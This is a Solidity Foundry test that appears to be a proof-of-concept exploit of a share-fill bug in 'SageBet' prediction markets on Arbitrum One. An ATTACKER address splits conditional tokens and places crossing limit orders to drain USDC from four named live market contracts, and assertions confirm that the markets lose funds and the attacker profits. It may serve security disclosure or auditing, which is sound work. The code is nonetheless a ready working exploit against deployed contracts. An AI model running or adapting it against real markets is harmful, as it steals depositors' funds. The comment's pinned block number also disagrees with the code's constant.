// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IConditionalTokens {
    function splitPosition(address collateralToken, bytes32 parentCollectionId, bytes32 conditionId, uint256[] calldata partition, uint256 amount) external;
    function setApprovalForAll(address operator, bool approved) external;
}
interface IMarket {
    function collateralToken() external view returns (address);
    function conditionalToken() external view returns (address);
    function conditionId() external view returns (bytes32);
    function minAmount() external view returns (uint256);
    function fee() external view returns (uint256);
    function isMarketActive() external view returns (bool);
    function limitOrderSell(uint256 outcome, uint256 price, uint256 amountShares) external returns (bytes32);
    function marketBuy(uint256 outcome, uint256 amount, uint256 maxPrice) external;
}

/// @notice Fresh-pin re-derivation of the SageBet Market._fillOrdersShares conditional-share bug.
/// Pinned at Arbitrum One block 536383100 (2026-12-24T20:03:52Z).
contract FreshPinProof is Test {
    address constant USDC_E = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant CTF = 0x4D47db23E76c529C0651646633eef69FCe202Ef1;
    address constant M0 = 0x7a67A8d70F3316F608519F5AAC3fAfd52e41BE7A;
    address constant M1 = 0x5fddE22b3a6a5B15059f47844f04424D7d981915;
    address constant M2 = 0x77da7f75A998c0Bba3dDe2507393cBAE9B56f20d;
    address constant M3 = 0x6Cf33B87D9818a6135751646c553a8D5F59b13eF;
    address constant ATTACKER = address(0xA11CE);
    uint256 constant PIN = 536389736;
    uint256 constant F_SMALL = 973_000;

    function _split(bytes32 cond, uint256 amount) internal {
        uint256[] memory partition = new uint256[](2);
        partition[0] = 1; partition[1] = 2;
        IConditionalTokens(CTF).splitPosition(USDC_E, bytes32(0), cond, partition, amount);
    }

    function _drainSimple(address market, uint256 createPrice) internal returns (uint256 profit) {
        IMarket m = IMarket(market);
        IERC20 usdc = IERC20(USDC_E);
        uint256 bal0 = usdc.balanceOf(ATTACKER);
        uint256 b0 = usdc.balanceOf(market);
        uint256 p = 1_000_000 - createPrice;
        vm.startPrank(ATTACKER);
        _split(m.conditionId(), F_SMALL);
        m.limitOrderSell(1, createPrice, F_SMALL);
        m.limitOrderSell(0, p, F_SMALL);
        vm.stopPrank();
        uint256 bal1 = usdc.balanceOf(ATTACKER);
        profit = bal1 - bal0;
        emit log_named_address("market", market);
        emit log_named_uint(" market USDC before", b0);
        emit log_named_uint(" market USDC after", usdc.balanceOf(market));
        emit log_named_uint(" attacker USDC delta", profit);
        assertLt(usdc.balanceOf(market), b0, "market must lose USDC");
        assertGt(profit, 0, "attacker must profit");
    }

    function _drainM0() internal returns (uint256 profit) {
        IMarket m = IMarket(M0);
        IERC20 usdc = IERC20(USDC_E);
        uint256 bal0 = usdc.balanceOf(ATTACKER);
        uint256 b0 = usdc.balanceOf(M0);
        uint256 F = 454_000;
        vm.startPrank(ATTACKER);
        m.marketBuy(0, 10_001, 1_000_000);
        _split(m.conditionId(), F);
        m.limitOrderSell(0, 100_001, F);
        m.limitOrderSell(1, 899_999, F);
        vm.stopPrank();
        uint256 bal1 = usdc.balanceOf(ATTACKER);
        profit = bal1 > bal0 ? bal1 - bal0 : 0;
        emit log_named_address("market", M0);
        emit log_named_uint(" market USDC before", b0);
        emit log_named_uint(" market USDC after", usdc.balanceOf(M0));
        emit log_named_uint(" attacker USDC delta (lb)", bal1 - bal0);
        assertLt(usdc.balanceOf(M0), b0, "M0 must lose USDC");
        assertGt(bal1, bal0, "M0 attacker USDC delta must be positive");
    }

    function test_sagebet_conditional_fill_drain_fresh_pin() public {
        uint256 forkBlock = vm.envOr("FORK_BLOCK", PIN);
        vm.createSelectFork(vm.envString("RPC_URL"), forkBlock);
        // Verify live state preconditions
        assertTrue(IMarket(M0).isMarketActive());
        assertEq(IMarket(M0).fee(), 15000);
        assertEq(IMarket(M0).minAmount(), 10000);
        assertEq(IERC20(USDC_E).balanceOf(M0), 1_749_647);
        assertEq(IERC20(USDC_E).balanceOf(M1), 58_372);
        assertEq(IERC20(USDC_E).balanceOf(M2), 56_641);
        assertEq(IERC20(USDC_E).balanceOf(M3), 56_223);
        deal(USDC_E, ATTACKER, 10_000_000);
        vm.startPrank(ATTACKER);
        IERC20(USDC_E).approve(CTF, type(uint256).max);
        IERC20(USDC_E).approve(M0, type(uint256).max);
        IConditionalTokens(CTF).setApprovalForAll(M0, true);
        IConditionalTokens(CTF).setApprovalForAll(M1, true);
        IConditionalTokens(CTF).setApprovalForAll(M2, true);
        IConditionalTokens(CTF).setApprovalForAll(M3, true);
        vm.stopPrank();

        uint256 startBal = IERC20(USDC_E).balanceOf(ATTACKER);
        // Order: M0 first with 0.464 USDC working capital, then small markets
        uint256 p0 = _drainM0();
        uint256 p1 = _drainSimple(M1, 800001);
        uint256 p2 = _drainSimple(M2, 100001);
        uint256 p3 = _drainSimple(M3, 100001);
        uint256 endBal = IERC20(USDC_E).balanceOf(ATTACKER);
        emit log_named_uint("total USDC delta raw", endBal - startBal);
        emit log_named_uint("sum market deltas", p0 + p1 + p2 + p3);
        assertEq(endBal - startBal, p0 + p1 + p2 + p3, "accounting mismatch");
        assertGt(endBal, startBal, "total must be positive");
    }

    function test_negative_control_inactive_market_blocked() public {
        uint256 forkBlock = vm.envOr("FORK_BLOCK", PIN);
        vm.createSelectFork(vm.envString("RPC_URL"), forkBlock);
        address inactive = 0xe8FB5b50E3eFC3fc61d467BBA420d3f82f96e1A1;
        assertFalse(IMarket(inactive).isMarketActive());
        assertEq(IERC20(USDC_E).balanceOf(inactive), 14_793_106);
        deal(USDC_E, ATTACKER, 10_000_000);
        vm.startPrank(ATTACKER);
        IERC20(USDC_E).approve(inactive, type(uint256).max);
        IConditionalTokens(CTF).setApprovalForAll(inactive, true);
        vm.expectRevert(bytes("E1"));
        IMarket(inactive).limitOrderSell(1, 900000, 1000);
        vm.stopPrank();
    }
}
